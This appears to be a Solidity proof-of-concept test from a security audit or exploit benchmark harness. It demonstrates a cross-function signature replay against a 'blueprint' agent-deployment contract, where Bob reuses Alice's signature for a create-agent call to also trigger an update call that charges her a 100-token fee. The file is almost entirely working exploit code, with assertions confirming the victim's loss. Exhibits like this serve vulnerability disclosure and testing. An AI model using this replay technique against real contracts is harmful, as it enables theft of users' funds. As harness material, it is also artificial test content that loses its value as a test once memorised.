// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_268_L15_r1 is ExhibitHarness {
    uint256 private constant ALICE_PK = 0xA11CE;
    uint256 private constant UPDATE_FEE = 100e18;
    address private constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

    string private constant PROPOSAL = "base64Proposal";
    string private constant SERVER = "app.crestal.network";

    address private alice;
    address private bob;
    bytes32 private proj;

    function exploit() internal override {
        alice = vm.addr(ALICE_PK);
        bob = address(0xB0B);
        proj = keccak256("cross-function-signature-replay");

        _setupAdmin();
        _fundAndRegister();

        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes memory sig = _signCreateAgentDigest();

        // Bob submits Alice's signature to createAgentWithTokenWithSig.
        vm.prank(bob);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            proj, PROPOSAL, address(0), SERVER, address(mockToken), sig
        );

        // Worker picks up the deployment request so update config is allowed.
        vm.prank(WORKER);
        blueprint.submitDeploymentRequest(proj, requestID);

        uint256 beforeBal = mockToken.balanceOf(alice);

        // Bob replays the same signature against updateWorkerDeploymentConfigWithSig.
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), proj, requestID, PROPOSAL, sig
        );

        uint256 afterBal = mockToken.balanceOf(alice);
        assertEq(beforeBal - afterBal, UPDATE_FEE, "victim not charged update fee");
        assertLt(afterBal, beforeBal, "no victim fund loss");

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
    }

    function _setupAdmin() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), UPDATE_FEE);
    }

    function _fundAndRegister() private {
        mockToken.mint(alice, 1000e18);
        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
    }

    function _signCreateAgentDigest() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(proj, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
